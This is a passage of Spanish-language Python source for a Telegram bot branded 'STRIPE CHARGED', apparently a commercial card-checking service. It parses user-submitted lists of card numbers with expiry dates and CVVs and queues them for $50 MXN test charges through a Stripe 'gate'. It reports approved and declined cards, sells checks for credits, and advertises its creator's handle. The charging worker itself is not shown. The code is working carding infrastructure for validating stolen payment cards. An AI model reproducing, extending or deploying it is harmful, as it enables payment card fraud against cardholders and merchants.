    patron = re.compile(r'(\d{15,16})[|/]?\s*(\d{2})[|/]\s*(\d{2,4})[|/]\s*(\d{3,4})')

    tarjetas_validas = []
    tarjetas_rechazadas = []

    for linea in texto_entrada.splitlines():
        linea = linea.strip()
        if not linea:
            continue
        coincidencia = patron.search(linea)
        if not coincidencia:
            tarjetas_rechazadas.append((linea, "FORMATO_MAL"))
            continue

        cc, mes, anio, cvv = coincidencia.groups()
        es_valida, resultado = validar_tarjeta(cc, mes, anio, cvv)

        if es_valida:
            linea_limpia = f"{cc}|{mes}|{resultado}|{cvv}"
            tarjetas_validas.append(linea_limpia)
        else:
            tarjetas_rechazadas.append((linea, resultado))

    if tarjetas_rechazadas:
        reporte_descartes = "⚠️ <b>Tarjetas omitidas (Sin cobro de créditos):</b>\n\n"
        for item, motivo in tarjetas_rechazadas[:20]:
            reporte_descartes += f"❌ <code>{item}</code> ➔ <b>{motivo}</b>\n"
        bot.send_message(chat_id, reporte_descartes, parse_mode="HTML")

    if not tarjetas_validas:
        bot.send_message(
            chat_id, 
            "⛔ Ninguna tarjeta válida para procesar.\n\n"
            "💡 Si tienes un texto sin formato, usa @filtro_carbon_bot para ordenarlos.",
            parse_mode="HTML"
        )
        return

    # LIMPIAR LA COLA DE TAREAS ANTES DE INSERTAR NUEVAS
    while not cola_tareas.empty():
        try:
            cola_tareas.get_nowait()
            cola_tareas.task_done()
        except queue.Empty:
            break

    with estado_lock:
        estado["en_progreso"] = True
        estado["detener"] = False
        estado["total"] = len(tarjetas_validas)
        estado["procesados"] = 0
        estado["exitosos"] = 0
        estado["fallidos"] = 0
        estado["lista_exitos"] = []
        estado["lista_fallos"] = []
        estado["usuario_actual"] = username
        estado["chat_id_actual"] = chat_id
        estado["user_id_actual"] = user_id

    global contador_expiradas
    contador_expiradas += len([r for r in tarjetas_rechazadas if r[1] == "EXPIRADA"])

    for linea_cc in tarjetas_validas:
        cola_tareas.put({
            "linea_cc": linea_cc,
            "chat_id": chat_id,
            "user_id": user_id
        })

    bot.send_message(
        chat_id,
        f"🚀 <b>Lote aceptado en STRIPE CHARGED</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📦 <b>Tarjetas en cola:</b> <code>{len(tarjetas_validas)}</code>\n"
        f"💵 <b>Monto de prueba:</b> <code>$50 MXN</code>\n"
        f"👑 <b>By:</b> @juanper33z",
        parse_mode="HTML"
    )

    notificar_propietario(
        f"🚀 <b>NUEVO CHEQUEO INICIADO (STRIPE CHARGED)</b>\n"
        f"• <b>Usuario:</b> @{username} (<code>{user_id}</code>)\n"
        f"• <b>Total de CCs:</b> {len(tarjetas_validas)}"
    )


@bot.message_handler(commands=["start"])
def cmd_start(message):
    uid = message.from_user.id
    uname = message.from_user.username
    creado, saldo = registrar_usuario(uid, uname)

    msg = f"👋 <b>¡Bienvenido, {message.from_user.first_name}!</b>\n"
    msg += "━━━━━━━━━━━━━━━━━━━━━━\n"
    if creado:
        msg += f"🎉 <b>¡Bono de bienvenida!</b> Has recibido <code>{formatear_saldo(CREDITOS_INICIALES)}</code> créditos gratis.\n\n"
    msg += (
        f"⚡ <b>Gate Disponible:</b> STRIPE CHARGED ($50 MXN)\n"
        f"💰 <b>Tus créditos actuales:</b> <code>{formatear_saldo(saldo)}</code>\n"
        f"👑 <b>Creador:</b> @juanper33z\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "👇 Selecciona una opción del menú para comenzar:"
    )
    bot.send_message(message.chat.id, msg, parse_mode="HTML", reply_markup=obtener_menu_principal())


@bot.message_handler(commands=["id", "me", "perfil"])
def cmd_mi_perfil(message):
    """Muestra al cliente su ID, su Username y sus créditos actuales."""
    uid = message.from_user.id
    uname = message.from_user.username or "Sin usuario"
    registrar_usuario(uid, message.from_user.username)
    saldo = obtener_saldo(uid)

    texto = (
        "👤 <b>TUS DATOS DE PERFIL</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        f"• <b>Nombre:</b> {message.from_user.first_name}\n"
        f"• <b>Username:</b> @{uname}\n"
        f"• <b>ID de Telegram:</b> <code>{uid}</code>\n"
        f"• <b>Créditos disponibles:</b> <code>{formatear_saldo(saldo)}</code> 💰\n"
        "━━━━━━━━━━━━━━━━━━━━━━\n"
        "👑 <b>Soporte / Recargas:</b> @juanper33z"
    )
    bot.send_message(message.chat.id, texto, parse_mode="HTML")


@bot.message_handler(commands=["creditos", "credit"])
def cmd_gestion_creditos(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del administrador.")
        return

    partes = message.text.split()
    if len(partes) < 3:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso incorrecto del comando.</b>\n\n"
            "Formatos válidos:\n"
            "• <code>/creditos ID_o_Username +20</code> (para sumar)\n"
            "• <code>/creditos ID_o_Username -10</code> (para restar)\n"
            "• <code>/creditos ID_o_Username 50</code> (establece/suma directa)",
            parse_mode="HTML"
        )
        return

    identificador = partes[1]
    param_cant = partes[2]

    try:
        if param_cant.startswith("+"):
            cantidad = float(param_cant[1:])
        elif param_cant.startswith("-"):
            cantidad = -float(param_cant[1:])
        else:
            cantidad = float(param_cant)
    except ValueError:
        bot.send_message(message.chat.id, "❌ Cantidad inválida. Debe ser un número (ej: <code>+20</code> o <code>-10</code>).", parse_mode="HTML")
        return

    exito, resultado = modificar_creditos_por_identificador(identificador, cantidad)
    if not exito:
        bot.send_message(message.chat.id, f"❌ {resultado}", parse_mode="HTML")
        return

    uid_afectado, uname_afectado, nuevo_saldo = resultado
    cant_fmt = formatear_saldo(cantidad)
    signo_str = f"+{cant_fmt}" if cantidad >= 0 else str(cant_fmt)

    bot.send_message(
        message.chat.id,
        f"✅ <b>CRÉDITOS ACTUALIZADOS CON ÉXITO</b>\n\n"
        f"• <b>Usuario:</b> @{uname_afectado}\n"
        f"• <b>ID:</b> <code>{uid_afectado}</code>\n"
        f"• <b>Modificación:</b> <code>{signo_str}</code> créditos\n"
        f"• <b>Nuevo saldo total:</b> <b>{formatear_saldo(nuevo_saldo)}</b> créditos",
        parse_mode="HTML"
    )

    try:
        bot.send_message(
            int(uid_afectado),
            f"🔔 <b>¡El administrador ha actualizado tus créditos!</b>\n\n"
            f"• <b>Cambio:</b> <code>{signo_str}</code> créditos\n"
            f"• <b>Tu nuevo saldo:</b> <b>{formatear_saldo(nuevo_saldo)}</b> créditos",
            parse_mode="HTML"
        )
    except Exception:
        pass


@bot.message_handler(commands=["anuncio", "broadcast"])
def cmd_anuncio(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del propietario.")
        return

    texto_anuncio = ""
    if message.reply_to_message:
        texto_anuncio = message.reply_to_message.text or message.reply_to_message.caption
    else:
        partes = message.text.split(maxsplit=1)
        if len(partes) > 1:
            texto_anuncio = partes[1]

    if not texto_anuncio:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso correcto:</b>\n"
            "• <code>/anuncio Tu mensaje aquí</code>\n"
            "• O responde a un mensaje con <code>/anuncio</code>",
            parse_mode="HTML"
        )
        return

    clientes = cargar_clientes()
    if not clientes:
        bot.send_message(message.chat.id, "❌ No hay usuarios registrados.", parse_mode="HTML")
        return

    enviados = 0
    fallidos = 0
    
    msg_estado = bot.send_message(message.chat.id, "📢 <b>Enviando anuncio masivo...</b>", parse_mode="HTML")

    for uid in list(clientes.keys()):
        try:
            bot.send_message(
                int(uid),
                f"📢 <b>ANUNCIO DEL ADMINISTRADOR (@juanper33z)</b>\n\n{texto_anuncio}",
                parse_mode="HTML"
            )
            enviados += 1
            time.sleep(0.05)
        except Exception:
            fallidos += 1

    bot.edit_message_text(
        f"✅ <b>ANUNCIO ENVIADO CON ÉXITO</b>\n\n"
        f"• <b>Entregados:</b> {enviados}\n"
        f"• <b>Fallidos:</b> {fallidos}\n"
        f"• <b>Total en BD:</b> {len(clientes)}",
        chat_id=message.chat.id,
        message_id=msg_estado.message_id,
        parse_mode="HTML"
    )


@bot.message_handler(commands=['stop', 'detener', 'parar'])
def cmd_stop_proceso(message):
    user_id = message.from_user.id
    chat_id = message.chat.id

    with estado_lock:
        if not estado["en_progreso"]:
            bot.send_message(chat_id, "⚠️ No hay ningún proceso en ejecución.")
            return
        estado["detener"] = True
        estado["en_progreso"] = False

    while not cola_tareas.empty():
        try:
            cola_tareas.get_nowait()
            cola_tareas.task_done()
        except queue.Empty:
            break

    bot.send_message(chat_id, "🛑 <b>El proceso ha sido detenido por el usuario.</b>", parse_mode="HTML")
    resumen_texto = generar_resumen_proceso(user_id)
    bot.send_message(chat_id, resumen_texto, parse_mode="HTML")
    
    notificar_propietario(f"🛑 <b>Proceso detenido manualmente</b> por @{message.from_user.username or 'Anonimo'}")
    notificar_usuarios_en_espera()


@bot.callback_query_handler(func=lambda call: True)
def callback_listener(call):
    chat_id = call.message.chat.id
    user_id = call.from_user.id

    try:
        bot.answer_callback_query(call.id)
    except Exception:
        pass

    if call.data == "btn_check_ccs":
        solicitar_datos_ccs(chat_id, user_id)
    elif call.data == "btn_saldo":
        saldo = obtener_saldo(user_id)
        bot.send_message(
            chat_id,
            f"💰 <b>ESTADO DE TU CUENTA</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"💎 <b>Créditos disponibles:</b> <code>{formatear_saldo(saldo)}</code>\n"
            f"👑 <b>Recargas:</b> @juanper33z",
            parse_mode="HTML"
        )
    elif call.data == "btn_instrucciones":
        inst = (
            "📖 <b>GUÍA Y TARIFAS — STRIPE CHARGED</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            "⚡ <b>Gate Activo:</b> STRIPE CHARGED\n"
            "💵 <b>Cargo Realizado:</b> $50 MXN\n"
            "🚀 <b>Motor:</b> Peticiones HTTP de alta velocidad\n\n"
            "📌 <b>FORMATO ACEPTADO:</b>\n"
            "Envía una lista o archivo <code>.txt</code> con el formato:\n"
            "<code>CC|MM|AAAA|CVV</code>\n"
            "💡 <i>Ordena listas desordenadas en @filtro_carbon_bot</i>\n\n"
            "💰 <b>SISTEMA DE COBRO DE CRÉDITOS:</b>\n"
            f"• 🎁 <b>Bono de Bienvenida:</b> <code>{formatear_saldo(CREDITOS_INICIALES)}</code> créditos gratis.\n"
            f"• ✅ <b>Éxito (SUCCESS):</b> Se descuentan <code>{formatear_saldo(COSTO_SUCCESS)}</code> créditos (Cargo de $50 MXN aprobado).\n"
            f"• ❌ <b>Fallo (FAIL):</b> Se descuentan <code>{COSTO_FAIL}</code> créditos (Cargo de $50 MXN rechazado).\n"
            "• ⏳ <b>Expiradas / Mal Formato:</b> Se omiten sin costo.\n\n"
            "🔍 <b>COMANDOS ÚTILES:</b>\n"
            "• <code>/id</code> o <code>/me</code> ➔ Consulta tu perfil y saldo.\n"
            "• <code>/stop</code> ➔ Detiene el lote en curso.\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n"
            "👑 <b>Creador y Propietario:</b> @juanper33z"
        )
        bot.send_message(chat_id, inst, parse_mode="HTML")
    elif call.data == "btn_avisar":
        with espera_lock:
            usuarios_espera_alerta.add(chat_id)
        bot.send_message(chat_id, "🔔 Te notificaremos en cuanto el gate <b>STRIPE CHARGED</b> quede libre.", parse_mode="HTML")


if __name__ == "__main__":
    threading.Thread(target=worker_principal, daemon=True, name="Worker-HTTP").start()
    print("🤖 Bot STRIPE CHARGED (Railway Ready) en marcha...")
    bot.infinity_polling(timeout=20, long_polling_timeout=10)
